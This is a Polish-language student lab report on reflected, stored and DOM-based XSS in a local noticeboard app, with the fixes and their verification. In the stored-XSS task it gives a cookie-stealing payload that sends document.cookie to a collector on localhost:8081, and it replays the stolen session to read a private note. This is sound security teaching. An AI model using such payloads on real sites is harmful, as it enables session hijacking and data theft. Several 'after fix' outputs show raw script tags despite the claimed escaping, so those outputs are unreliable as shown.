Zadanie 1 - XSS odbity

Ładunek:
http://127.0.0.1:8080/szukaj?q=%3Cscript%3Edocument.body.style.background=%22red%22;document.title=%22XSS-odbity%22;%3C/script%3E

<script>document.body.style.background="red";document.title="XSS-odbity";</script>

Przed poprawką:
<!doctype html>
<meta charset='utf-8'>
<title>Szukaj</title>
<h1>
    Wyniki wyszukiwania dla: <script>
        document.body.style.background = "red";
        document.title = "XSS-odbity";
    </script>
</h1>
<ul></ul>
<p>
    <a href='/'>Powrót</a>
</p>

Po poprawce:
<!doctype html>
<meta charset='utf-8'>
<title>Szukaj</title>
<h1>Wyniki wyszukiwania dla: <script>document.body.style.background="red";document.title="XSS-odbity";</script></h1>
<ul></ul>
<p>
    <a href='/'>Powrót</a>
</p>

Naprawa podatności: app.py, linijka 37 - escape(fraza)

Test, że wyszukiwarka nadal działa dla zwykłego słowa:
curl -i "http://127.0.0.1:8080/szukaj?q=konsultacje"
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.12.16
Content-Type: text/html; charset=utf-8
Content-Length: 219

<!doctype html><meta charset='utf-8'><title>Szukaj</title><h1>Wyniki wyszukiwania dla: konsultacje</h1><ul><li>anna: Witajcie na tablicy ogłoszeń! Konsultacje w piątek o 12:00.</li></ul><p><a href='/'>Powrót</a></p>

Wyjaśnienie:
Kodowanie wyjścia (escape) zabezpiecza przed każdym znacznikiem HTML i każdym sposobem jego zapisu, niezależnie od użytej nazwy czy wielkości liter, podczas gdy filtrowanie samego słowa "script" można łatwo obejść innymi znacznikami wykonującymi JavaScript (np. <img onerror=...>, <svg onload=...>), więc nie usuwa przyczyny podatności, a jedynie blokuje jeden konkretny ładunek.

Zadanie 2 - XSS zapisany i przejęcie sesji

Ładunek w ogłoszeniu:
<img src=x onerror="new Image().src='http://localhost:8081/?c='+encodeURIComponent(document.cookie)">

Odczytane document.cookie ze zbieracza przed poprawką:
docker compose logs zbieracz
zbieracz-1  | ZEBRANO: /?c=session=eyJ1enl0a293bmlr...
zbieracz-1  | ZEBRANO: /?c=session=eyJ1enl0a293bmlr...

Użycie skradzionego tokenu do odczytania notatki Anny:
curl -i -b "session=eyJ1enl0a293bmlr..." http://127.0.0.1:8080/notatka
HTTP/1.1 200 OK
<h1>Notatka użytkownika anna</h1>
<p>Prywatna notatka Anny: kod do szafki w pracowni 4721 (fikcyjny).</p>

Nagłówek Set-Cookie przed zmianą (bez HttpOnly):
curl -i -d "login=anna&haslo=anna-lab6" http://127.0.0.1:8080/logowanie
Set-Cookie: session=eyJ1enl0a293bmlr...; Path=/

Naprawa podatności: app.py, linijka 10 - zmiana SESSION_COOKIE_HTTPONLY na True

Nagłówek Set-Cookie po zmianie (z HttpOnly):
curl -i -d "login=anna&haslo=anna-lab6" http://127.0.0.1:8080/logowanie
Set-Cookie: session=eyJ1enl0a293bmlr...; HttpOnly; Path=/

Wpis zbieracza po zmianie:
zbieracz-1  | ZEBRANO: /?c=
zbieracz-1  | ZEBRANO: /?c=
zbieracz-1  | ZEBRANO: /?c=

Wyjaśnienie:
HttpOnly uniemożliwia jedynie odczyt ciasteczka sesji przez JavaScript (dlatego document.cookie zwraca teraz pusty ciąg), ale nie zapobiega wstrzyknięciu i wykonaniu złośliwego skryptu w przeglądarce ofiary - atakujący może nim nadal wykonywać inne działania w imieniu zalogowanego użytkownika, po prostu nie wykradnie samego tokenu tą konkretną metodą.

Zadanie 3 - Naprawa i Content Security Policy

Ładunek odbity - przed poprawką:
http://127.0.0.1:8080/szukaj?q=%3Cscript%3Edocument.body.style.background=%22red%22;document.title=%22XSS-odbity%22;%3C/script%3E
Tytuł karty: XSS-odbity, tło strony zmienione na czerwone

Ładunek zapisany - przed poprawką:
<script>document.title='XSS-zapisany'</script>
<li><b>anna</b>: <script>document.title='XSS-zapisany'</script></li>
Tytuł karty: XSS-zapisany

Ładunek DOM - przed poprawką:
http://127.0.0.1:8080/podglad#<img src=x onerror="document.title='XSS-DOM'">
Tytuł karty: XSS-DOM

Naprawa podatności:
- tablica.html, linijka 11: <li><b>{{ autor }}</b>: {{ tresc }}</li> (usunięcie |safe)
- nowy plik aplikacja/static/podglad.js z textContent zamiast innerHTML
- podglad.html, zmiana od linijki 6: <div id="podglad"></div> <script src="{{ url_for('static', filename='podglad.js') }}"></script>
- app.py, linijka 75: nagłówek CSP przez @app.after_request

Test odbity po naprawie:
curl -s "http://127.0.0.1:8080/szukaj?q=%3Cscript%3Edocument.title=%27XSS-odbity%27%3C/script%3E"
<!doctype html><meta charset='utf-8'><title>Szukaj</title><h1>Wyniki wyszukiwania dla: <script>document.title='XSS-odbity'</script></h1><ul></ul><p><a href='/'>Powrót</a></p>

Test zapisany po naprawie:
curl -s http://127.0.0.1:8080/
<title>Tablica ogłoszeń</title>
...
<li><b>student</b>: <script>document.title='XSS-zapisany'</script></li>

Tytuł karty pozostał "Tablica ogłoszeń" - skrypt się nie wykonał.

Test DOM po naprawie:
http://127.0.0.1:8080/podglad#<img src=x onerror="document.title='XSS-DOM'">
Tytuł strony nie zmienia się, w podglądzie widoczny jest dosłowny tekst <img src=x onerror="document.title='XSS-DOM'"> jako tekst.

Test tekstu ze znakami specjalnymi i polskimi:
Dodane ogłoszenie: Zażółć gęślą jaźń: <b>pogrubienie</b> & "cudzysłów" 'apostrof'

curl -s http://127.0.0.1:8080/
<li><b>student</b>: Zażółć gęślą jaźń: <b>pogrubienie</b> & "cudzysłów" 'apostrof'</li>

Tekst wyświetla się dosłownie, polskie znaki poprawnie, tag <b> widoczny jako tekst a nie jako pogrubienie.

Nagłówek CSP:
curl -i http://127.0.0.1:8080/ | grep -i content-security-policy
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'

Wyjaśnienie:
CSP jest dodatkową warstwą obrony (ogranicza np. wykonywanie skryptów inline i ładowanie zasobów spoza 'self'), ale nie zastępuje kodowania wyjścia - gdyby dane nadal trafiały do HTML bez escapowania, XSS nadal byłby możliwy w przeglądarkach lub sytuacjach, w których CSP nie zadziała w pełni; właściwe kodowanie usuwa przyczynę podatności, a CSP jedynie zmniejsza skutki, gdyby coś się jednak prześlizgnęło.